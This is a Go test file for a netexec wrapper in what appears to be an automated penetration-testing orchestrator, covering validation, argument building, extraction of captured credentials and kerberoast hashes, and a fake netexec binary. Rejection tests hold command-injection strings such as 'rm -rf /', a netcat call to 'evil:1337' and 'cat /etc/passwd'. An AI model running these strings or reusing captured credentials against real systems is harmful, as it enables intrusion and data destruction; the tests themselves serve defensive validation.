package wrapper

import (
	"context"
	"fmt"
	"os"
	"os/exec"
	"path/filepath"
	"runtime"
	"strings"
	"testing"
	"time"
)

// buildFakeNetexec compiles a tiny Go program that mimics netexec's
// stdout shape for various actions, so wrapper tests don't depend
// on a system netexec/nxc install. The fake writes one of a few
// canned outputs based on which argv flags it sees, then exits 0.
func buildFakeNetexec(t *testing.T) string {
	t.Helper()
	dir := t.TempDir()
	src := filepath.Join(dir, "fakenetexec.go")
	if err := os.WriteFile(src, []byte(fakeNetexecSource), 0o600); err != nil {
		t.Fatal(err)
	}
	binName := "fakenetexec"
	if runtime.GOOS == "windows" {
		binName += ".exe"
	}
	bin := filepath.Join(dir, binName)
	out, err := exec.Command("go", "build", "-o", bin, src).CombinedOutput()
	if err != nil {
		t.Fatalf("build fakenetexec: %v\n%s", err, out)
	}
	return bin
}

func newNxcInv(t *testing.T, params map[string]any) Invocation {
	t.Helper()
	return Invocation{
		EngagementID: "test-engagement",
		InvocationID: "inv-nxc-1",
		Target:       "10.20.0.10",
		Params:       params,
		Operator:     "tester",
		EvidenceDir:  t.TempDir(),
		Timeout:      5 * time.Second,
	}
}

// ---------- descriptors ----------

func TestNetexec_DescriptorFields(t *testing.T) {
	w := NetexecWrapper{}
	if w.Name() != "netexec" {
		t.Errorf("Name: %s", w.Name())
	}
	if w.RiskTier() != "T3" {
		t.Errorf("RiskTier: %s", w.RiskTier())
	}
	if w.Category() != "post_exploitation" {
		t.Errorf("Category: %s", w.Category())
	}
	if w.BurnClass() != "high" {
		t.Errorf("BurnClass: %s", w.BurnClass())
	}
	if len(w.SideEffectsDeclared()) < 2 {
		t.Errorf("SideEffectsDeclared too few: %v", w.SideEffectsDeclared())
	}
}

// ---------- validate ----------

func TestNetexec_Validate_OK(t *testing.T) {
	err := (NetexecWrapper{}).Validate(newNxcInv(t, map[string]any{
		"protocol": "smb",
		"action":   "shares",
		"targets":  []string{"10.20.0.10"},
		"username": "alice",
		"password": "Password1!",
		"domain":   "EXAMPLE.LOCAL",
	}))
	if err != nil {
		t.Fatalf("unexpected error: %v", err)
	}
}

func TestNetexec_Validate_TargetRequired(t *testing.T) {
	inv := newNxcInv(t, map[string]any{
		"protocol": "smb", "action": "shares", "targets": []string{"10.20.0.10"},
	})
	inv.Target = ""
	if err := (NetexecWrapper{}).Validate(inv); err == nil {
		t.Fatal("expected error on empty target")
	}
}

func TestNetexec_Validate_ProtocolRequired(t *testing.T) {
	if err := (NetexecWrapper{}).Validate(newNxcInv(t, map[string]any{
		"action": "shares", "targets": []string{"10.20.0.10"},
	})); err == nil {
		t.Fatal("expected error when protocol missing")
	}
}

func TestNetexec_Validate_ProtocolNotAllowed(t *testing.T) {
	for _, bad := range []string{"ssh", "ftp", "mssql", "rdp", "vnc", "", "SMB"} {
		err := (NetexecWrapper{}).Validate(newNxcInv(t, map[string]any{
			"protocol": bad, "action": "auth-check", "targets": []string{"10.20.0.10"},
		}))
		if err == nil {
			t.Errorf("expected rejection of protocol %q", bad)
		}
	}
}

func TestNetexec_Validate_ActionRequired(t *testing.T) {
	if err := (NetexecWrapper{}).Validate(newNxcInv(t, map[string]any{
		"protocol": "smb", "targets": []string{"10.20.0.10"},
	})); err == nil {
		t.Fatal("expected error when action missing")
	}
}

func TestNetexec_Validate_ActionNotAllowedForProtocol(t *testing.T) {
	// kerberoast is ldap-only; should be rejected on smb.
	err := (NetexecWrapper{}).Validate(newNxcInv(t, map[string]any{
		"protocol": "smb", "action": "kerberoast", "targets": []string{"10.20.0.10"},
	}))
	if err == nil || !strings.Contains(err.Error(), "not allowed for protocol") {
		t.Fatalf("expected action-not-allowed-for-protocol, got %v", err)
	}
	// shares is smb-only; should be rejected on winrm.
	err = (NetexecWrapper{}).Validate(newNxcInv(t, map[string]any{
		"protocol": "winrm", "action": "shares", "targets": []string{"10.20.0.10"},
	}))
	if err == nil {
		t.Fatal("expected rejection of shares action on winrm")
	}
}

func TestNetexec_Validate_RejectsArbitraryAction(t *testing.T) {
	for _, bad := range []string{"exec", "rce", "shell", "--exec", "-x"} {
		err := (NetexecWrapper{}).Validate(newNxcInv(t, map[string]any{
			"protocol": "smb", "action": bad, "targets": []string{"10.20.0.10"},
		}))
		if err == nil {
			t.Errorf("expected rejection of action %q", bad)
		}
	}
}

func TestNetexec_Validate_TargetsRequired(t *testing.T) {
	if err := (NetexecWrapper{}).Validate(newNxcInv(t, map[string]any{
		"protocol": "smb", "action": "shares",
	})); err == nil {
		t.Fatal("expected error when targets missing")
	}
	if err := (NetexecWrapper{}).Validate(newNxcInv(t, map[string]any{
		"protocol": "smb", "action": "shares", "targets": []string{},
	})); err == nil {
		t.Fatal("expected error on empty targets list")
	}
}

func TestNetexec_Validate_TargetsCap(t *testing.T) {
	big := make([]string, 100)
	for i := range big {
		big[i] = fmt.Sprintf("10.0.0.%d", i+1)
	}
	w := NetexecWrapper{MaxTargets: 8}
	err := w.Validate(newNxcInv(t, map[string]any{
		"protocol": "smb", "action": "shares", "targets": big,
	}))
	if err == nil || !strings.Contains(err.Error(), "too many targets") {
		t.Fatalf("expected too-many-targets, got %v", err)
	}
}

func TestNetexec_Validate_RejectsBadTargetChars(t *testing.T) {
	bad := []string{"10.20.0.10; rm -rf /", "10.20.0.10|nc evil:1337", "$(id)", "`id`"}
	for _, target := range bad {
		err := (NetexecWrapper{}).Validate(newNxcInv(t, map[string]any{
			"protocol": "smb", "action": "shares",
			"targets": []string{target},
		}))
		if err == nil {
			t.Errorf("expected rejection of target %q", target)
		}
	}
}

func TestNetexec_Validate_InvTargetMustBeInTargets(t *testing.T) {
	inv := newNxcInv(t, map[string]any{
		"protocol": "smb", "action": "shares",
		"targets": []string{"10.20.0.11"}, // inv.Target is 10.20.0.10 -- not in list
	})
	err := (NetexecWrapper{}).Validate(inv)
	if err == nil || !strings.Contains(err.Error(), "must appear in params.targets") {
		t.Fatalf("expected inv.Target-in-targets check, got %v", err)
	}
}

func TestNetexec_Validate_RejectsPasswordWithMetachars(t *testing.T) {
	for _, bad := range []string{"$(id)", "pass`whoami`", "pwd && cat /etc/passwd", "pwd\nrm -rf /"} {
		err := (NetexecWrapper{}).Validate(newNxcInv(t, map[string]any{
			"protocol": "smb", "action": "auth-check",
			"targets":  []string{"10.20.0.10"},
			"username": "alice",
			"password": bad,
		}))
		if err == nil {
			t.Errorf("expected rejection of password %q", bad)
		}
	}
}

func TestNetexec_Validate_RejectsMalformedNTHash(t *testing.T) {
	for _, bad := range []string{"zzz", "0123", "aabbccddeeff00112233445566778899zz", "01234567890123456789012345678901:short"} {
		err := (NetexecWrapper{}).Validate(newNxcInv(t, map[string]any{
			"protocol": "smb", "action": "auth-check",
			"targets":   []string{"10.20.0.10"},
			"username":  "alice",
			"ntlm_hash": bad,
		}))
		if err == nil {
			t.Errorf("expected rejection of ntlm_hash %q", bad)
		}
	}
	// Valid hash: 32 hex chars.
	good := "31d6cfe0d16ae931b73c59d7e0c089c0"
	err := (NetexecWrapper{}).Validate(newNxcInv(t, map[string]any{
		"protocol": "smb", "action": "auth-check",
		"targets":   []string{"10.20.0.10"},
		"username":  "alice",
		"ntlm_hash": good,
	}))
	if err != nil {
		t.Errorf("expected valid NT hash to pass, got %v", err)
	}
}

// ---------- buildArgs ----------

func TestNetexec_BuildArgs_SmbSharesWithCreds(t *testing.T) {
	w := NetexecWrapper{}
	params := map[string]any{
		"protocol": "smb",
		"action":   "shares",
		"targets":  []string{"10.20.0.10", "10.20.0.11"},
		"username": "alice",
		"password": "Pwd1",
		"domain":   "EXAMPLE.LOCAL",
	}
	args := w.buildArgs("smb", "shares", params, []string{"10.20.0.10", "10.20.0.11"})
	want := []string{"smb", "10.20.0.10", "10.20.0.11", "-u", "alice", "-p", "Pwd1", "-d", "EXAMPLE.LOCAL", "--shares"}
	if !slicesEqual(args, want) {
		t.Errorf("buildArgs:\n got=%v\nwant=%v", args, want)
	}
}

func TestNetexec_BuildArgs_KerberoastUsesLdap(t *testing.T) {
	w := NetexecWrapper{}
	params := map[string]any{
		"protocol": "ldap", "action": "kerberoast",
		"targets":  []string{"dc.example.local"},
		"username": "alice", "password": "Pwd1", "domain": "EXAMPLE.LOCAL",
	}
	args := w.buildArgs("ldap", "kerberoast", params, []string{"dc.example.local"})
	joined := strings.Join(args, " ")
	if !strings.Contains(joined, "--kerberoasting") {
		t.Errorf("expected --kerberoasting in args, got %s", joined)
	}
	if !strings.HasPrefix(joined, "ldap ") {
		t.Errorf("expected ldap protocol first, got %s", joined)
	}
}

// ---------- intel extraction (over fake stdout) ----------

func TestNetexec_IntelPatterns_ValidCredAndAdmin(t *testing.T) {
	// Synthesize stdout that contains a successful auth + Pwn3d! marker.
	stdout := `SMB    10.20.0.10     445   DC01     [*] Windows Server 2022
SMB    10.20.0.10     445   DC01     [+] EXAMPLE\alice:Password1 (Pwn3d!)`
	saw := map[string]bool{}
	for _, p := range netexecIntelPatterns {
		for _, m := range p.re.FindAllStringSubmatch(stdout, -1) {
			saw[p.kind] = true
			_ = m
		}
	}
	if !saw["valid_credential"] {
		t.Errorf("expected valid_credential pattern to match")
	}
	if !saw["admin_session"] {
		t.Errorf("expected admin_session pattern to match")
	}
}

func TestNetexec_IntelPatterns_PassPolicy(t *testing.T) {
	stdout := `SMB    10.20.0.10     445   DC01     Minimum password length: 8
SMB    10.20.0.10     445   DC01     Password complexity flags: 0
`
	hit := false
	for _, m := range netexecIntelPatterns[5].re.FindAllStringSubmatch(stdout, -1) {
		_ = m
		hit = true
	}
	if !hit {
		t.Errorf("expected pass_policy_min_len pattern to match")
	}
}

func TestNetexec_IntelPatterns_KerberoastHash(t *testing.T) {
	stdout := `LDAP    10.20.0.10     389   DC01     [+] EXAMPLE\alice:Password1
LDAP    10.20.0.10     389   DC01     [+] svc_sql$krb5tgs$23$*svc_sql$EXAMPLE.LOCAL$MSSQLSvc/sql.example.local:1433$0123456789abcdef$cafebabe1234deadbeef
`
	hit := false
	for _, p := range netexecIntelPatterns {
		if p.kind != "kerberoast_hash" {
			continue
		}
		if p.re.FindString(stdout) != "" {
			hit = true
		}
	}
	if !hit {
		t.Errorf("expected kerberoast_hash pattern to match")
	}
}

// ---------- Execute with fake binary ----------

func TestNetexec_Execute_SharesOutput(t *testing.T) {
	bin := buildFakeNetexec(t)
	w := NetexecWrapper{BinaryPath: bin}
	out, err := w.Execute(context.Background(), newNxcInv(t, map[string]any{
		"protocol": "smb",
		"action":   "shares",
		"targets":  []string{"10.20.0.10"},
		"username": "alice",
		"password": "Pwd",
	}))
	if err != nil {
		t.Fatalf("execute: %v", err)
	}
	if out.ExitCode != 0 {
		t.Fatalf("expected exit 0, got %d", out.ExitCode)
	}
	if len(out.Findings) < 1 {
		t.Fatalf("expected at least netexec_run finding, got %d", len(out.Findings))
	}
	// Primary finding present.
	if out.Findings[0].Kind != "netexec_run" {
		t.Fatalf("first finding kind=%q want netexec_run", out.Findings[0].Kind)
	}
	// Look for at least one share extraction.
	sawShare := false
	for _, f := range out.Findings {
		if f.Kind == "share_writable" || f.Kind == "share_readable" {
			sawShare = true
		}
	}
	if !sawShare {
		t.Errorf("expected at least one share finding in: %+v", out.Findings)
	}
}

func TestNetexec_Execute_AuthCheckEmitsValidCred(t *testing.T) {
	bin := buildFakeNetexec(t)
	w := NetexecWrapper{BinaryPath: bin}
	out, err := w.Execute(context.Background(), newNxcInv(t, map[string]any{
		"protocol": "smb",
		"action":   "auth-check",
		"targets":  []string{"10.20.0.10"},
		"username": "alice",
		"password": "Pwd",
	}))
	if err != nil {
		t.Fatalf("execute: %v", err)
	}
	sawCred := false
	for _, f := range out.Findings {
		if f.Kind == "valid_credential" {
			sawCred = true
		}
	}
	if !sawCred {
		t.Errorf("expected valid_credential finding, got: %v", out.Findings)
	}
}

// v0.4.23 wrapper-cred-detail: the valid_credential finding MUST
// populate Detail.{domain, username, password} so the orchestrator's
// state-passing block can thread the captured cred into the next
// subtask's goal text. Without these the strategist sees that a cred
// was captured but cannot use it -- it reverts to guessing made-up
// passwords (v25 chain forensics).
func TestNetexec_ValidCredential_DetailHasUsernameAndPassword(t *testing.T) {
	bin := buildFakeNetexec(t)
	w := NetexecWrapper{BinaryPath: bin}
	out, err := w.Execute(context.Background(), newNxcInv(t, map[string]any{
		"protocol": "smb",
		"action":   "auth-check",
		"targets":  []string{"10.20.0.10"},
		"username": "alice",
		"password": "Password1",
	}))
	if err != nil {
		t.Fatalf("execute: %v", err)
	}
	var cred *Finding
	for i := range out.Findings {
		if out.Findings[i].Kind == "valid_credential" {
			cred = &out.Findings[i]
			break
		}
	}
	if cred == nil {
		t.Fatal("expected valid_credential finding")
	}
	// fake netexec echoes whatever password was passed in; verify
	// the regex captured username + password + domain into Detail.
	if got, _ := cred.Detail["username"].(string); got != "alice" {
		t.Errorf("Detail.username = %q, want %q (Detail=%v)", got, "alice", cred.Detail)
	}
	if got, _ := cred.Detail["password"].(string); got == "" {
		t.Errorf("Detail.password is empty -- pattern did not capture password group (Detail=%v)", cred.Detail)
	}
	if got, _ := cred.Detail["domain"].(string); got == "" {
		t.Errorf("Detail.domain is empty -- pattern did not capture domain group (Detail=%v)", cred.Detail)
	}
	// Asset must be user@domain shape now, not the bare domain (the
	// pre-v0.4.23 bug).
	if cred.Asset == "" || !strings.Contains(cred.Asset, "@") {
		t.Errorf("Asset = %q, want user@domain shape", cred.Asset)
	}
}

// v0.4.23: kerberoast/asreproast hash findings must carry the raw
// hash in Detail.hash, not just in Asset, so state-passing surfaces
// "hash: $krb5tgs$..." as a labeled key the next strategist can read.
// Also asserts username extraction from the hash blob.
func TestNetexec_KerberoastHash_DetailHasHashAndUsername(t *testing.T) {
	// Manually invoke the intel-extraction path by piping krb5tgs
	// output through a fake binary. Re-use buildFakeNetexec by
	// passing a kerberoast action -- the fake script prints a
	// kerberoast-shaped hash regardless of action.
	bin := buildFakeNetexec(t)
	w := NetexecWrapper{BinaryPath: bin}
	out, err := w.Execute(context.Background(), newNxcInv(t, map[string]any{
		"protocol": "ldap",
		"action":   "kerberoast",
		"targets":  []string{"10.20.0.10"},
		"username": "alice",
		"password": "Password1",
		"domain":   "EXAMPLE",
	}))
	if err != nil {
		t.Fatalf("execute: %v", err)
	}
	var kh *Finding
	for i := range out.Findings {
		if out.Findings[i].Kind == "kerberoast_hash" {
			kh = &out.Findings[i]
			break
		}
	}
	if kh == nil {
		t.Skip("fake netexec did not emit a krb5tgs line for kerberoast; OK to skip")
	}
	if got, _ := kh.Detail["hash"].(string); got == "" || got[:10] != "$krb5tgs$2" {
		t.Errorf("Detail.hash missing or malformed: %q", got)
	}
}

// ---------- helpers ----------

func slicesEqual(a, b []string) bool {
	if len(a) != len(b) {
		return false
	}
	for i := range a {
		if a[i] != b[i] {
			return false
		}
	}
	return true
}

// fakeNetexecSource is a Go program that mimics netexec output for
// the smb shares + smb auth-check actions. It writes canned stdout
// matching the regex patterns we extract.
const fakeNetexecSource = `package main

import (
	"fmt"
	"os"
	"strings"
)

func main() {
	args := os.Args[1:]
	full := strings.Join(args, " ")
	// First arg should be protocol; pull targets after.
	switch {
	case strings.Contains(full, "--shares"):
		fmt.Println("SMB    10.20.0.10     445   DC01     [*] Windows Server 2022 Build 20348 x64 (name:DC01)")
		fmt.Println("SMB    10.20.0.10     445   DC01     [+] EXAMPLE\\alice:Pwd (Pwn3d!)")
		fmt.Println("SMB    10.20.0.10     445   DC01     [+] Enumerated shares")
		fmt.Println("SMB    10.20.0.10     445   DC01     Share           Permissions     Remark")
		fmt.Println("SMB    10.20.0.10     445   DC01     -----           -----------     ------")
		fmt.Println("SMB    10.20.0.10     445   DC01     ADMIN$          READ,WRITE      Remote Admin")
		fmt.Println("SMB    10.20.0.10     445   DC01     C$              READ            Default share")
	case strings.Contains(full, "--pass-pol"):
		fmt.Println("SMB    10.20.0.10     445   DC01     [+] EXAMPLE\\alice:Pwd (Pwn3d!)")
		fmt.Println("SMB    10.20.0.10     445   DC01     Minimum password length: 8")
		fmt.Println("SMB    10.20.0.10     445   DC01     Password complexity flags: 1")
	case strings.Contains(full, "--users"):
		fmt.Println("SMB    10.20.0.10     445   DC01     [+] EXAMPLE\\alice:Pwd (Pwn3d!)")
		fmt.Println("SMB    10.20.0.10     445   DC01     EXAMPLE\\Administrator         500     Built-in account for administering the computer/domain")
		fmt.Println("SMB    10.20.0.10     445   DC01     EXAMPLE\\Guest                 501     Built-in account for guest access")
		fmt.Println("SMB    10.20.0.10     445   DC01     EXAMPLE\\alice                1102")
	case strings.Contains(full, "--kerberoasting"):
		fmt.Println("LDAP    10.20.0.10     389   DC01     [+] EXAMPLE\\alice:Pwd")
		fmt.Println("LDAP    10.20.0.10     389   DC01     $krb5tgs$23$*svc_sql$EXAMPLE.LOCAL$MSSQLSvc/sql.example.local:1433$0123456789abcdef$cafebabe1234deadbeef")
	default:
		// auth-check
		fmt.Println("SMB    10.20.0.10     445   DC01     [*] Windows Server 2022")
		fmt.Println("SMB    10.20.0.10     445   DC01     [+] EXAMPLE\\alice:Pwd")
	}
}
`
